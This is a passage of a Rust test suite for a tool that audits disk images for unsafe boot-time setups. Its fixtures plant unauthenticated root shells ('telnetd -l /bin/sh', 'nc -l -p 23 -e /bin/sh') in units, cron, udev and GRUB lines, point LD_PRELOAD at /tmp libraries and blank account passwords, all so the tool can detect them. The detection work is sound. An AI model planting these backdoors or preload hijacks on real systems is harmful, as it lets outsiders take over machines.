    little.file("/usr/lib/systemd/systemd", 0o755, linked().bytes());
    assert!(why(&little, rule).contains("Only an initial memory disk with systemd in it"));
    // The form of programs for small processors.
    little.file("/sbin/init", 0o755, "bFLT\0\0\0\x04");
    assert_eq!(with(&little, rule), ["pass"]);
}

/// What a compiled program does is outside of what the rule says, whoever
/// starts it and whoever brought it.
#[test]
fn a_compiled_generator_is_named_and_costs_no_answer() {
    let place = "/usr/lib/systemd/system-generators";
    let little = with_systemd();
    let path = format!("{place}/own-generator");
    little.file(&path, 0o755, linked().bytes()).file(
        &format!("{place}/systemd-fstab-generator"),
        0o755,
        linked().bytes(),
    );
    let rules = little.look(None);
    let result = of(&rules, REMOTE);
    assert_eq!(result.outcome, Outcome::Pass, "{result:?}");
    let note = result.note.as_deref().unwrap_or_default();
    assert!(
        note.contains("1 program writes units at the start: `"),
        "{note}"
    );
    assert!(note.contains(&path) && !note.contains("fstab"), "{note}");
}

/// What a file is does not depend on who registered it.
#[test]
fn without_the_package_database_the_answers_are_the_same() {
    let own = "/usr/local/sbin/start-it";
    let generator = "/usr/lib/systemd/system-generators/zz";
    let system = |text: &str| {
        let little = starting(own, &[&linked().bytes()[..], text.as_bytes()].concat());
        little.file(generator, 0o755, linked().bytes());
        little
    };
    for text in ["\0/usr/sbin/telnetd\0", "\0nothing\0"] {
        let answers = |little: &Little| {
            let rules = little.look(None);
            ["no-remote-shell-at-boot", "system-files-owned-by-root"].map(|id| {
                let one = of(&rules, id);
                (one.outcome, one.note.clone(), format!("{:?}", one.findings))
            })
        };
        let without = answers(&system(text));
        let little = system(text);
        register(&little, &[own, generator]);
        assert_eq!(answers(&little), without, "{text}");
        assert_ne!(without[0].0, Outcome::NotAnswered);
    }
}

/// `. "./$(basename $file)"` names a file only once it runs.
#[test]
fn a_path_that_is_not_whole_is_no_file() {
    for line in [
        "cd /etc/x; for file in $(ls); do . \"./$(basename $file)\"; done",
        ". \"$(which more)\"",
        ". /etc/",
        "sh \"$1\"",
        "sh ./",
    ] {
        let script = format!("#!/bin/sh\n{line}\nexit 0\n");
        let little = starting("/usr/local/sbin/start-it", script.as_bytes());
        little.dir("/etc/default/start-it", 0o755);
        assert_eq!(
            says(&little, None, REMOTE),
            ["pass"],
            "{line}: {}",
            note(&little)
        );
    }
}

/// A kernel, an image: nobody starts it as a script, whatever its size is.
#[test]
fn what_is_no_text_is_not_read_as_a_script() {
    let little = starting(
        "/usr/local/sbin/start-it",
        b"#!/bin/sh\nfor kernel in /boot/vmlinuz-*; do $kernel; done\n",
    );
    for (path, head) in [
        ("/boot/vmlinuz-1", &b"MZ\0\0"[..]),
        ("/boot/vmlinuz-2", b"\x1f\x8b\0\0"),
    ] {
        little.file(path, 0o755, head);
        let file = std::fs::OpenOptions::new()
            .write(true)
            .open(little.path(path));
        file.unwrap().set_len(17 * 1024 * 1024).unwrap();
    }
    assert_eq!(says(&little, None, REMOTE), ["pass"], "{}", note(&little));
    // A script that is too long is one all the same.
    let long = ["#!/bin/sh\n", &"# more\n".repeat(17 * 1024 * 1024 / 7)].concat();
    little.file("/boot/vmlinuz-3", 0o755, long);
    assert!(note(&little).contains("/boot/vmlinuz-3"));
}

/// Shells drop a zero byte and go on. Only in its first line it makes most of
/// them take a file for a program, unless they are told to read it.
#[test]
fn a_zero_byte_hides_nothing() {
    let more = "/usr/local/lib/more";
    let of = |line: &str, says_it: &str, shell: &str| {
        let little = starting(
            "/usr/local/sbin/start-it",
            format!("#!/bin/sh\n{line}\n").as_bytes(),
        );
        little
            .file(more, 0o755, says_it)
            .file("/bin/dash", 0o755, linked().bytes())
            .file("/bin/busybox", 0o755, linked().bytes())
            .link("/bin/sh", shell);
        says(&little, None, REMOTE)
    };
    let found = [format!("{more}: telnetd")];
    let first = "\0\n/usr/sbin/telnetd -l /bin/sh\n";
    let later = "echo x\n/usr/sbin/tel\0netd -l /bin/sh\n";
    for line in [format!("sh {more}"), format!(". {more}"), more.to_string()] {
        assert_eq!(of(&line, later, "dash"), found, "{line}");
        assert_eq!(of(&line, first, "busybox"), found, "{line}");
    }
    assert_eq!(of(&format!(". {more}"), first, "dash"), found);
    // This shell does not start it. That the name stands in it is said.
    assert_eq!(of(more, first, "dash"), found);
}

/// A server in a branch is started only there, and the finding says where. That
/// it is started in any case counts for more, wherever that stands.
#[test]
fn a_server_in_a_branch_is_found_with_what_it_hangs_on() {
    let why = |script: &str| {
        let path = "/usr/local/sbin/start-it";
        let little = starting(path, format!("#!/bin/sh\n{script}\n").as_bytes());
        let rules = little.look(None);
        let findings = &of(&rules, REMOTE).findings;
        assert_eq!(findings.len(), 1, "{script}: {findings:?}");
        assert_eq!(findings[0].what, format!("{path}: telnetd"));
        findings[0].why.clone()
    };
    let hangs = "It is started only where `[ -e /run/open ]` succeeds.";
    assert!(why("[ -e /run/open ] && telnetd -l /bin/sh").ends_with(hangs));
    let each_time = why("[ -e /run/open ] && telnetd\ntelnetd -l /bin/sh");
    assert!(!each_time.contains("only where"), "{each_time}");
    let nobody = why("open() {\n  telnetd -l /bin/sh\n}\ntrue");
    let hangs = "Nothing is seen to call the function `open` that it stands in.";
    assert!(nobody.ends_with(hangs), "{nobody}");
}

/// `a='eval "$a"; eval "$a"'` never comes to an end.
#[test]
fn a_script_that_starts_itself_again_and_again_is_read_for_a_while() {
    let script = format!(
        "#!/bin/sh\na='{}'\neval \"$a\"\n",
        "eval \"$a\"; ".repeat(10)
    );
    let path = "/usr/local/sbin/start-it";
    let before = Work::begin();
    let little = starting(path, script.as_bytes());
    assert_eq!(says(&little, None, REMOTE), ["not_answered"]);
    assert!(note(&little).contains(path), "{}", note(&little));
    assert!(before.seconds() < 60, "{}", before.seconds());
}

/// The way from the first script to the last one may be long: every one is
/// read, and shells in shells are counted anew in each.
#[test]
fn scripts_that_start_scripts_are_followed() {
    let path = |number: usize| format!("/usr/local/lib/step-{number}");
    let little = starting(&path(0), format!("#!/bin/sh\n{}\n", path(1)).as_bytes());
    for number in 1..16 {
        let next = format!("#!/bin/sh\neval \"sh -c '{}'\"\n", path(number + 1));
        little.file(&path(number), 0o755, next);
    }
    little.file(
        &path(16),
        0o755,
        "#!/bin/sh\n/usr/sbin/telnetd -l /bin/sh\n",
    );
    assert_eq!(
        says(&little, None, REMOTE),
        [format!("{}: telnetd", path(16))]
    );
}

/// What only runs when the kernel is told a word for it: a menu for repairs, a
/// unit with a condition. The line says that it is not.
#[test]
fn what_waits_for_a_word_on_the_kernels_line() {
    let units = "/usr/lib/systemd/system";
    let base = |line: &str| {
        let little = with_systemd();
        if !line.is_empty() {
            little.file(
                "/boot/grub/grub.cfg",
                0o644,
                format!("linux /vmlinuz {line}\n"),
            );
        }
        little
    };
    let repairs = "/usr/lib/repairs/menu";
    let menu = |line: &str| {
        let little = base(line);
        little
            .file(
                "/usr/lib/systemd/system-generators/repairs",
                0o755,
                format!(
                    "#!/bin/sh\nset -- $(cat /proc/cmdline)\nfor word in \"$@\"; do\n\
                     if [ \"$word\" = \"recovery\" ]; then\n\
                     ln -sf {units}/repairs.service $2/default.target\nfi\ndone\n"
                ),
            )
            .file(
                &format!("{units}/repairs.service"),
                0o644,
                format!("[Service]\nExecStart={repairs}\n"),
            )
            .file(repairs, 0o755, "#!/bin/sh\n/usr/sbin/telnetd -l /bin/sh\n");
        little
    };
    let found = [format!("{repairs}: telnetd")];
    assert_eq!(says(&menu("root=/dev/a ro quiet"), None, REMOTE), ["pass"]);
    assert_eq!(says(&menu("root=/dev/a recovery"), None, REMOTE), found);
    // Without a line nobody knows.
    let unknown = menu("");
    assert_eq!(says(&unknown, None, REMOTE), ["not_answered"]);
    assert!(note(&unknown).contains(repairs), "{}", note(&unknown));

    let unit = |line: &str, condition: &str| {
        let little = base(line);
        little
            .file(
                &format!("{units}/x.service"),
                0o644,
                format!(
                    "[Unit]\nConditionKernelCommandLine={condition}\n\
                     [Service]\nExecStart=/usr/sbin/telnetd -l /bin/sh\n"
                ),
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/x.service",
                &format!("{units}/x.service"),
            );
        says(&little, None, REMOTE)
    };
    let found = [format!("{units}/x.service: telnetd")];
    for (line, condition, starts) in [
        ("quiet", "repair", false),
        ("quiet repair", "repair", true),
        ("quiet repair=2", "repair", true),
        ("quiet repair=2", "repair=1", false),
        ("quiet", "!repair", true),
        ("quiet repair", "!repair", false),
        ("", "repair", true),
    ] {
        let answer = unit(line, condition);
        match starts {
            true => assert_eq!(answer, found, "{line} {condition}"),
            false => assert_eq!(answer, ["pass"], "{line} {condition}"),
        }
    }
}

/// The rule about the first program says what comes before it.
#[test]
fn a_shell_in_the_initial_memory_disk_is_said() {
    let little = with_systemd();
    let of_first = |little: &Little| of(&little.look(None), "init-can-start").clone();
    let without = of_first(&little);
    little.file(
        "/boot/grub/grub.cfg",
        0o644,
        "linux /vmlinuz root=/dev/a rd.break\n",
    );
    let with = of_first(&little);
    assert_eq!(with.outcome, without.outcome);
    let note = with.note.unwrap_or_default();
    assert!(
        note.contains("rd.break") && note.contains("/boot/grub/grub.cfg"),
        "{note}"
    );
}

/// The answer is about the start the kernel's line asks for, and says so.
#[test]
fn another_target_is_said() {
    let little = with_systemd();
    little
        .file(
            "/usr/lib/systemd/system/x.service",
            0o644,
            "[Service]\nExecStart=/usr/sbin/telnetd -l /bin/sh\n",
        )
        .link(
            "/etc/systemd/system/multi-user.target.wants/x.service",
            "/usr/lib/systemd/system/x.service",
        )
        .file(
            "/usr/lib/systemd/system/rescue.target",
            0o644,
            "[Unit]\nRequires=sysinit.target\n",
        );
    assert_ne!(says(&little, None, REMOTE), ["pass"]);
    little.file(
        "/boot/grub/grub.cfg",
        0o644,
        "linux /vmlinuz root=/dev/a single\n",
    );
    assert_eq!(says(&little, None, REMOTE), ["pass"]);
    assert!(
        note(&little).contains("`rescue.target` instead of what is usual"),
        "{}",
        note(&little)
    );
}

/// Whoever can put a file where a library is named that comes before all others
/// has a part in every program that is started so.
#[test]
fn libraries_put_in_front_of_all_others() {
    const PATHS: &str = "library-paths-safe";
    const UNIT: &str = "/usr/lib/systemd/system/x.service";
    let base = || {
        let little = with_systemd();
        little
            .dir("/tmp", 0o1777)
            .dir("/var/tmp", 0o1777)
            .file("/usr/lib/own.so", 0o644, "")
            .file("/usr/bin/go", 0o755, linked().bytes())
            .file("/usr/sbin/cron", 0o755, linked().bytes())
            .file(
                "/usr/lib/systemd/system/cron.service",
                0o644,
                "[Service]\nExecStart=/usr/sbin/cron\n",
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/cron.service",
                "/usr/lib/systemd/system/cron.service",
            );
        little
    };
    let unit = |little: &Little, lines: &str| {
        little
            .file(UNIT, 0o644, format!("[Service]\n{lines}\n"))
            .link(
                "/etc/systemd/system/multi-user.target.wants/x.service",
                UNIT,
            );
    };
    let script = |little: &Little, lines: &str| {
        little.file(
            "/usr/local/sbin/start-it",
            0o755,
            format!("#!/bin/sh\n{lines}\n"),
        );
        unit(little, "ExecStart=/usr/local/sbin/start-it");
    };
    assert_eq!(says(&base(), None, PATHS), ["pass"]);
    type Put<'p> = &'p dyn Fn(&Little);
    let wrong: &[(&str, Put)] = &[
        ("/etc/ld.so.preload", &|l| {
            l.file("/etc/ld.so.preload", 0o644, "/usr/lib/own.so /tmp/x.so\n");
        }),
        ("/etc/environment", &|l| {
            l.file(
                "/etc/environment",
                0o644,
                "LD_LIBRARY_PATH=\"/usr/lib:/tmp/lib\"\n",
            );
        }),
        ("/etc/security/pam_env.conf", &|l| {
            l.file(
                "/etc/security/pam_env.conf",
                0o644,
                "LD_PRELOAD DEFAULT=/var/tmp/x.so\n",
            );
        }),
        ("/etc/environment.d/x.conf", &|l| {
            l.file("/etc/environment.d/x.conf", 0o644, "LD_AUDIT=/tmp/x.so\n");
        }),
        ("/etc/systemd/system.conf", &|l| {
            l.file(
                "/etc/systemd/system.conf",
                0o644,
                "[Manager]\nDefaultEnvironment=A=1 \"LD_LIBRARY_PATH=/tmp\"\n",
            );
        }),
        (UNIT, &|l| {
            unit(
                l,
                "ExecStart=/usr/bin/go\nEnvironment=\"LD_PRELOAD=own.so /tmp/x.so\"",
            )
        }),
        ("/etc/default/x", &|l| {
            unit(l, "ExecStart=/usr/bin/go\nEnvironmentFile=-/etc/default/x");
            l.file("/etc/default/x", 0o644, "LD_AUDIT=/tmp/x.so\n");
        }),
        // Seen from where the service is started.
        (UNIT, &|l| {
            unit(l, "ExecStart=/usr/bin/go\nWorkingDirectory=/tmp\nEnvironment=LD_LIBRARY_PATH=/usr/lib:")
        }),
        ("/usr/local/sbin/start-it", &|l| {
            script(l, "LD_PRELOAD=/tmp/x.so go")
        }),
        ("/usr/local/sbin/start-it", &|l| {
            script(l, "LIB=/tmp\nexport LD_LIBRARY_PATH=$LIB/lib\ngo")
        }),
        ("/etc/cron.d/x", &|l| {
            l.file(
                "/etc/cron.d/x",
                0o644,
                "LD_PRELOAD=/tmp/x.so\n@daily root go\n",
            );
        }),
        ("/boot/grub/grub.cfg", &|l| {
            l.file(
                "/boot/grub/grub.cfg",
                0o644,
                "linux /vmlinuz systemd.setenv=LD_PRELOAD=/tmp/x.so\n",
            );
        }),
        // The kernel gives what it does not know to the first program.
        ("/boot/grub/grub.cfg", &|l| {
            l.file(
                "/boot/grub/grub.cfg",
                0o644,
                "linux /vmlinuz LD_PRELOAD=/tmp/x.so\n",
            );
        }),
        // Not there yet, and somebody can make the place; there, and not root's.
        ("/etc/ld.so.preload", &|l| {
            l.file("/etc/ld.so.preload", 0o644, "/tmp/not/there/x.so");
        }),
        ("/etc/ld.so.preload", &|l| {
            l.file("/etc/ld.so.preload", 0o644, "/usr/lib/own.so");
            l.owner("/usr/lib/own.so", 1000, 1000);
        }),
    ];
    for (by, put) in wrong {
        let little = base();
        put(&little);
        assert_eq!(says(&little, None, PATHS), [by.to_string()]);
    }
    let right: &[Put] = &[
        &|l| {
            l.file(
                "/etc/ld.so.preload",
                0o644,
                "# /tmp/x.so\n/usr/lib/own.so own.so /opt/none/x.so\n",
            );
        },
        &|l| {
            l.file(
                "/etc/environment",
                0o644,
                "LD_LIBRARY_PATH=/usr/lib\nOTHER=/tmp\n",
            );
        },
        &|l| {
            unit(
                l,
                "ExecStart=/usr/bin/go\nEnvironment=LD_LIBRARY_PATH=/usr/lib:",
            )
        },
        &|l| {
            unit(l, "ExecStart=/usr/bin/go\nEnvironment=LD_PRELOAD=/tmp/x.so\nUnsetEnvironment=LD_PRELOAD")
        },
        // Nobody starts this one.
        &|l| {
            l.file(
                UNIT,
                0o644,
                "[Service]\nExecStart=/usr/bin/go\nEnvironment=LD_PRELOAD=/tmp/x.so\n",
            );
        },
        &|l| script(l, "if [ -n \"$LD_PRELOAD\" ]; then go; fi"),
    ];
    for (number, put) in right.iter().enumerate() {
        let little = base();
        put(&little);
        assert_eq!(says(&little, None, PATHS), ["pass"], "{number}");
    }
    // Where the unit asks for something first, it says that too.
    let service = "[Service]\nExecStart=/usr/bin/go\nEnvironment=LD_PRELOAD=/tmp/x.so\n";
    for (asks, is_said) in [("", false), ("[Unit]\nConditionPathExists=/etc/x\n", true)] {
        let little = base();
        unit(&little, "");
        little.file(UNIT, 0o644, format!("{asks}{service}"));
        assert_eq!(says(&little, None, PATHS), [UNIT]);
        assert_eq!(
            why(&little, PATHS).contains("conditions in this unit"),
            is_said
        );
    }
}

/// Accounts that are only made at the first start stand in the report, with
/// what the disk says of them.
#[test]
fn what_the_first_start_makes_is_said() {
    let system = || {
        let little = with_systemd();
        little
            .file("/usr/bin/cloud-init", 0o755, linked().bytes())
            .file(
                "/usr/lib/systemd/system/x.service",
                0o644,
                "[Service]\nExecStart=/usr/bin/cloud-init init\n",
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/x.service",
                "/usr/lib/systemd/system/x.service",
            )
            .file(
                "/etc/cloud/cloud.cfg",
                0o644,
                "users:\n  - default\ndisable_root: true\nssh_pwauth: false\nsystem_info:\n  \
                 default_user:\n    name: ubuntu\n    sudo: [\"ALL=(ALL) NOPASSWD:ALL\"]\n",
            );
        little
    };
    let said = |little: &Little| {
        let seen = crate::look::look(&crate::Look {
            root: &little.path("/"),
            system: None,
            partitions: &[],
            partition_ids: &[],
            beside: &[],
        });
        let limits = seen.limits.into_iter();
        limits
            .filter(|one| one.starts_with("Cloud-init"))
            .collect::<Vec<_>>()
    };
    let little = system();
    let first = said(&little);
    assert_eq!(first.len(), 2, "{first:?}");
    assert!(
        first[0].contains("`ubuntu` when it finds data for this machine"),
        "{first:?}"
    );
    assert!(
        first[0].contains("without being asked for a password"),
        "{first:?}"
    );
    // In one file more: what stands in the last one counts.
    little.file(
        "/etc/cloud/cloud.cfg.d/90-own.cfg",
        0o644,
        "datasource_list: [ NoCloud, None ]\nsystem_info: {default_user: {name: me}}\ndisable_root: false\n",
    );
    let first = said(&little);
    assert!(
        // One file names it, and the other one says what it may do.
        first[0].contains(
            "`me` at the first start (`/etc/cloud/cloud.cfg.d/90-own.cfg` and `/etc/cloud/cloud.cfg`)"
        ),
        "{first:?}"
    );
    assert!(first[2].contains("lets root log in over SSH"), "{first:?}");
    // Which groups it is in, and what becomes of its home.
    little.file(
        "/etc/cloud/cloud.cfg.d/95-more.cfg",
        0o644,
        "system_info: {default_user: {name: me, groups: [users, wheel]}}\n",
    );
    let home = |settings: &str| {
        little.file("/etc/login.defs", 0o644, settings);
        said(&little)[0].contains("Everybody gets into the home that is made for it")
    };
    assert!(!home("UMASK 022\n"));
    little.file("/usr/sbin/useradd", 0o755, linked().bytes());
    assert!(home("#HOME_MODE 0700\nUMASK\t\t022\n"));
    assert!(!home("HOME_MODE\t0700\nUMASK\t\t022\n"));
    assert!(!home("UMASK\t\t077\n"));
    let first = said(&little);
    assert!(
        first[0].contains("`me`, in the groups `users` and `wheel`, at the first start"),
        "{first:?}"
    );
    // One that is there keeps its home and its groups. It gets the rest.
    little.file("/etc/passwd", 0o644, "me:x:1000:1000::/home/me:/bin/sh\n");
    assert_eq!(
        said(&little)[0],
        "Cloud-init changes the account `me`, which is there already, at the first start \
         (`/etc/cloud/cloud.cfg.d/95-more.cfg` and `/etc/cloud/cloud.cfg`), which may then do \
         everything as root without being asked for a password. Its settings have no password for \
         it and no key; what comes from outside is not known."
    );
    // It was switched off, or it was done here.
    for path in [
        "/etc/cloud/cloud-init.disabled",
        "/var/lib/cloud/instance/sem/config_users_groups",
    ] {
        let little = system();
        little.file(path, 0o644, "");
        assert!(said(&little).is_empty(), "{path}");
    }
}

/// `NoCloud` is told where its data is: by a path, or by the name of a file
/// system. What cannot be found there leaves no answer.
#[test]
fn data_for_the_first_start_is_where_the_settings_say() {
    const EMPTY: &str = "no-empty-password";
    let system = |settings: &str| {
        let little = with_systemd();
        little
            .file("/usr/bin/cloud-init", 0o755, linked().bytes())
            .file(
                "/usr/lib/systemd/system/x.service",
                0o644,
                "[Service]\nExecStart=/usr/bin/cloud-init init\n",
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/x.service",
                "/usr/lib/systemd/system/x.service",
            )
            .file(
                "/etc/cloud/cloud.cfg",
                0o644,
                "users: [default]\nsystem_info: {default_user: {name: field}}\n",
            )
            .file("/etc/cloud/cloud.cfg.d/50-place.cfg", 0o644, settings);
        little
    };
    let data = "#cloud-config\nchpasswd:\n  users:\n  - {name: field, password: x, type: text}\n\
                runcmd:\n- passwd -d www\n- nc -l -p 23 -e /bin/sh\n";
    let by_path = "datasource_list: [NoCloud, None]\n\
                   datasource: {NoCloud: {seedfrom: file:///srv/first/}}\n";
    let by_name = "datasource: {NoCloud: {fs_label: firmware}}\n";
    let whole = |settings: &str, place: &str| {
        let little = system(settings);
        little
            .file("/usr/bin/nc", 0o755, linked().bytes())
            .file("/usr/bin/passwd", 0o755, linked().bytes())
            .file(
                "/etc/fstab",
                0o644,
                "LABEL=FIRMWARE /mnt/fat vfat defaults 0 2\n",
            );
        if !place.is_empty() {
            little.file(&format!("{place}/user-data"), 0o644, data);
        }
        little
    };
    for (settings, place) in [(by_path, "/srv/first"), (by_name, "/mnt/fat")] {
        let little = whole(settings, place);
        assert_eq!(
            says(&little, None, REMOTE),
            [format!("{place}/user-data: nc")]
        );
        assert_eq!(
            says(&little, None, EMPTY),
            [format!("{place}/user-data: www")]
        );
        let limits = little.limits().join("\n");
        let its = "Its password is on the disk as it is typed";
        assert!(limits.contains(its), "{settings}: {limits}");
        assert!(
            !limits.contains("No password for it"),
            "{settings}: {limits}"
        );
        // It is told where, and nothing is there.
        let little = whole(settings, "");
        assert_eq!(says(&little, None, REMOTE), ["not_answered"], "{settings}");
        let note = why_not(&little, REMOTE);
        assert!(note.contains("has cloud-init take its data from"), "{note}");
        // It was here before, and asks nobody any more.
        little.file("/etc/cloud/cloud-init.disabled", 0o644, "");
        assert_eq!(says(&little, None, REMOTE), ["pass"], "{settings}");
    }
    // Without such a word nobody misses anything, and what comes from the
    // network is on no disk.
    for settings in [
        "datasource_list: [NoCloud, None]\n",
        "datasource: {NoCloud: {seedfrom: http://10.0.0.1/}}\n",
    ] {
        let little = whole(settings, "");
        assert_eq!(says(&little, None, REMOTE), ["pass"], "{settings}");
    }
}

/// Why a rule has no answer.
fn why_not(little: &Little, id: &str) -> String {
    let rules = little.look(None);
    super::of(&rules, id).note.clone().unwrap_or_default()
}

/// A boot loader on a partition that the system never mounts tells the kernel
/// as much as any other.
#[test]
fn a_word_of_a_boot_loader_beside_the_system_starts_something_too() {
    let little = with_systemd();
    little.file(
        "/usr/lib/systemd/system-generators/systemd-run-generator",
        0o755,
        linked().bytes(),
    );
    let boot = Little::new();
    boot.file(
        "/boot/grub/grub.cfg",
        0o644,
        "linux /vmlinuz systemd.run=\"/usr/sbin/telnetd -l /bin/sh\"\n",
    );
    let beside = [crate::look::Beside::read(1, &boot.path("/"), |_| false)];
    let answer = |beside: &[crate::look::Beside]| {
        let seen = crate::look::look(&crate::Look {
            root: &little.path("/"),
            system: None,
            partitions: &[],
            partition_ids: &[],
            beside,
        });
        let rule = of(&seen.rules, REMOTE).clone();
        rule.findings
            .into_iter()
            .map(|one| one.what)
            .collect::<Vec<_>>()
    };
    assert!(answer(&[]).is_empty());
    assert_eq!(
        answer(&beside),
        ["partition 1: /boot/grub/grub.cfg: telnetd"]
    );
}

/// What is taken away at every start is not there when somebody would read it,
/// and a profile nobody reads costs no answer, wherever it comes from.
#[test]
fn files_that_come_and_go_with_the_start() {
    let system = |list: &str| {
        let little = with_systemd();
        little
            .file("/usr/bin/systemd-tmpfiles", 0o755, linked().bytes())
            .file("/usr/sbin/cron", 0o755, linked().bytes())
            .file(
                "/usr/lib/systemd/system/x.service",
                0o644,
                "[Service]\nExecStartPre=/usr/bin/systemd-tmpfiles --create --remove\nExecStart=/usr/sbin/cron\n",
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/x.service",
                "/usr/lib/systemd/system/x.service",
            )
            .file("/etc/cron.d/x", 0o644, "@reboot root /usr/sbin/telnetd -l /bin/sh\n")
            .file("/usr/share/greeting/profile.sh", 0o644, "/usr/sbin/telnetd -l /bin/sh\n")
            .file("/usr/lib/tmpfiles.d/x.conf", 0o644, list);
        little
    };
    let there = system("");
    assert_eq!(says(&there, None, REMOTE), ["/etc/cron.d/x: telnetd"]);
    for list in ["r /etc/cron.d/x\n", "R /etc/cron.d\n", "D /etc/cron.d\n"] {
        let gone = system(list);
        assert_eq!(says(&gone, None, REMOTE), ["pass"], "{list}{}", note(&gone));
    }
    // Only an empty directory is taken away like this.
    let stays = system("r /etc/cron.d\n");
    assert_eq!(says(&stays, None, REMOTE), ["/etc/cron.d/x: telnetd"]);
    // All that goes does so before anything is made, and the root never goes.
    for list in [
        "r /etc/cron.d/x\nf /etc/cron.d/x - - - - @reboot root /usr/sbin/telnetd -l /bin/sh\n",
        "R /etc/cron.d/*\nC /etc/cron.d - - - - /usr/share/greeting\n",
        "R /etc/cron.d\nL /etc/cron.d/x - - - - /usr/share/greeting/profile.sh\n",
        "R /\n",
    ] {
        assert_ne!(says(&system(list), None, REMOTE), ["pass"], "{list}");
    }
    // What is read before the lists are gone through has had its turn.
    let udev = system("r /etc/cron.d/x\nr /etc/udev/rules.d/x.rules\n");
    udev.file("/usr/lib/systemd/systemd-udevd", 0o755, linked().bytes())
        .file(
            "/etc/udev/rules.d/x.rules",
            0o644,
            "RUN+=\"/usr/sbin/telnetd -l /bin/sh\"\n",
        )
        .file(
            "/usr/lib/systemd/system/x.service",
            0o644,
            "[Service]\nExecStartPre=/usr/bin/systemd-tmpfiles --create --remove\n\
             ExecStart=/usr/lib/systemd/systemd-udevd\n",
        );
    assert_ne!(says(&udev, None, REMOTE), ["pass"]);
    let greeting = system(
        "r /etc/cron.d/x\nL /etc/profile.d/greeting.sh - - - - ../../usr/share/greeting/profile.sh\n",
    );
    assert_eq!(
        says(&greeting, None, REMOTE),
        ["pass"],
        "{}",
        note(&greeting)
    );
}

/// What is started by the settings of a program that is known, as it was seen
/// from inside of real systems, each with a harmless case beside it.
#[test]
fn what_known_programs_start_by_their_settings() {
    let starts = |little: &Little| -> Vec<String> {
        let startup = crate::facts::startup::Startup::read(&little.tree);
        let line = |one: &crate::facts::startup::Started| {
            let words = one.words.iter().map(|word| crate::text::shown(word));
            let words: Vec<String> = words.collect();
            let when = one.when.text().map(|when| format!(" [{when}]"));
            format!("{}{}", words.join(" "), when.unwrap_or_default())
        };
        startup.started.iter().map(line).collect()
    };
    let units = "/usr/lib/systemd/system";
    let generators = "/usr/lib/systemd/system-generators";
    let with_units = |all: &[&str]| {
        let little = with_systemd();
        for unit in all {
            let says = format!("[Service]\nExecStart=/bin/{unit} %i\n");
            little.file(&format!("{units}/{unit}.service"), 0o644, says);
        }
        for generator in ["systemd-getty-generator", "zram-generator"] {
            little.file(
                &format!("{generators}/{generator}"),
                0o755,
                linked().bytes(),
            );
        }
        little
    };
    let has = |little: &Little, line: &str| starts(little).iter().any(|one| one == line);

    // What checks a disk, lets it grow and mounts it anew, by the fstab.
    let names = [
        "systemd-remount-fs",
        "systemd-fsck-root",
        "systemd-fsck@",
        "systemd-growfs-root",
    ];
    let little = with_units(&names);
    little.file(
        "/etc/fstab",
        0o644,
        "PARTUUID=1 / ext4 rw,x-systemd.growfs 0 1\nLABEL=UEFI /boot/efi vfat umask=0077 0 1\n",
    );
    for line in [
        "/bin/systemd-remount-fs ",
        "/bin/systemd-fsck-root ",
        "/bin/systemd-growfs-root ",
        "/bin/systemd-fsck@ dev-disk-by\\x2dlabel-UEFI",
    ] {
        assert!(has(&little, line), "{line}: {:?}", starts(&little));
    }
    little.file("/etc/fstab", 0o644, "PARTUUID=1 /data ext4 rw 0 0\n");
    assert!(
        !starts(&little).iter().any(|line| line.contains("systemd-")),
        "{:?}",
        starts(&little)
    );

    // One for each encrypted disk, and none for those that wait to be asked.
    let little = with_units(&[]);
    little
        .file(
            "/usr/lib/systemd/systemd-cryptsetup",
            0o755,
            linked().bytes(),
        )
        .file(
            "/usr/lib/systemd/systemd-veritysetup",
            0o755,
            linked().bytes(),
        )
        .file(
            "/etc/crypttab",
            0o644,
            "# name device key options\ndata UUID=1 none luks\nlater /dev/b - noauto\n",
        )
        .file("/etc/veritytab", 0o644, "safe /dev/c /dev/d 00\n");
    for line in [
        "/usr/lib/systemd/systemd-cryptsetup attach data UUID=1 none luks",
        "/usr/lib/systemd/systemd-veritysetup attach safe /dev/c /dev/d 00",
    ] {
        assert!(has(&little, line), "{line}: {:?}", starts(&little));
    }
    assert!(!starts(&little).iter().any(|line| line.contains("later")));

    // A terminal: by the kernel's line, or by the firmware, which may name one.
    let little = with_units(&["serial-getty@"]);
    let perhaps = "/bin/serial-getty@ ttyAMA0 [the firmware names this terminal]";
    assert!(has(&little, perhaps), "{:?}", starts(&little));
    let told = |line: &str| {
        little.file(
            "/boot/grub/grub.cfg",
            0o644,
            format!("linux /vmlinuz {line}\n"),
        );
        starts(&little)
    };
    let by_the_line = told("console=tty1 console=ttyS1,115200");
    assert!(
        by_the_line.contains(&"/bin/serial-getty@ ttyS1".to_string()),
        "{by_the_line:?}"
    );
    assert!(
        !by_the_line.contains(&perhaps.to_string()),
        "{by_the_line:?}"
    );
    let off = told("console=ttyS1 systemd.getty_auto=no");
    assert!(
        !off.iter().any(|line| line.contains("serial-getty")),
        "{off:?}"
    );

    // A disk of compressed memory for each part of a file.
    let little = with_units(&["systemd-zram-setup@"]);
    assert!(!starts(&little).iter().any(|line| line.contains("zram")));
    little.file(
        "/usr/lib/systemd/zram-generator.conf",
        0o644,
        "# x\n[zram0]\nzram-size = 1\n",
    );
    assert!(
        has(&little, "/bin/systemd-zram-setup@ zram0"),
        "{:?}",
        starts(&little)
    );
    // The administrator's own file is taken instead.
    little.file("/etc/systemd/zram-generator.conf", 0o644, "# none\n");
    assert!(!starts(&little).iter().any(|line| line.contains("zram")));

    // OpenWrt's first program and its bus.
    let little = Little::new();
    little
        .file("/sbin/procd", 0o755, linked().bytes())
        .link("/sbin/init", "procd");
    assert!(starts(&little).is_empty());
    little.file("/sbin/ubusd", 0o755, linked().bytes());
    assert_eq!(starts(&little), ["/sbin/ubusd"]);
    // Its `/sbin/init` makes the system ready and becomes the other one, and a
    // terminal is a matter of a third.
    let first = [&linked().bytes()[..], b"\0/sbin/procd\0"].concat();
    little
        .remove("/sbin/init")
        .file("/sbin/init", 0o755, &first)
        .file(
            "/usr/libexec/login.sh",
            0o755,
            "#!/bin/sh\nexec /bin/ash --login\n",
        )
        .file(
            "/etc/inittab",
            0o644,
            "::askconsole:/usr/libexec/login.sh\n",
        );
    let without = starts(&little);
    assert!(without.contains(&"/sbin/procd".to_string()), "{without:?}");
    assert!(
